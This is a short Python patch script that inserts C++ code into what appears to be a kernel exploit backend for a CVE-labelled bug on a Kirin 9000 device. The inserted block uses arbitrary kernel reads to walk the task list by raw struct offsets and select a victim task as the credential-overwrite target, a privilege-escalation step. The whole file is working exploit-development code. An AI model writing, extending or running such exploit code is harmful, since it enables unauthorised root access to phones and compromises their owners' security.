#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""GLK_TASK_HOP=<n>: walk n steps back from the tail of the task list using only
the low 32 bits of each tasks.prev (the high half is borrowed from the previous
task -- they all live in the same slab region), then use the result as the L5
cred target.

Why: measured this round, `tasks.prev - 0x538` is *exactly* perf's child_task,
i.e. the leak points at the newest task -- which is one of the race threads, not
the victim.  The victim sits a few entries further back (the race threads are
created after it).
"""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

ANCHOR = '            uintptr_t victim_task = child_task;'
assert ANCHOR in s

BLOCK = ANCHOR + '''
            /* Walk back from the list tail, one 4-byte read per hop. */
            if (const char *hop_env = std::getenv("GLK_TASK_HOP")) {
                const long hops = strtol(hop_env, nullptr, 10);
                const uintptr_t init_task_alias = ghostlock::profile::slide_init_task();
                uint32_t lo = kread32(init_task_alias + 0x540);
                uintptr_t cur = (child_task & ~static_cast<uintptr_t>(0xffffffffULL)) | lo;
                for (long h = 0; h < hops && (cur >> 40) == 0xffffffULL; h++) {
                    cur -= 0x538;
                    pr_info("L5 hop %ld: task=0x%016zx\\n", h, cur);
                    if (h + 1 == hops) break;
                    const uint32_t nlo = kread32(cur + 0x540);
                    if (nlo == 0xffffffffU) break;
                    cur = (cur & ~static_cast<uintptr_t>(0xffffffffULL)) | nlo;
                }
                victim_task = cur - 0x538;
                pr_success("L5 hop: victim_task=0x%016zx (hops=%ld)\\n",
                           victim_task, hops);
            }
'''
s = s.replace(ANCHOR, BLOCK, 1)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('GLK_TASK_HOP added')
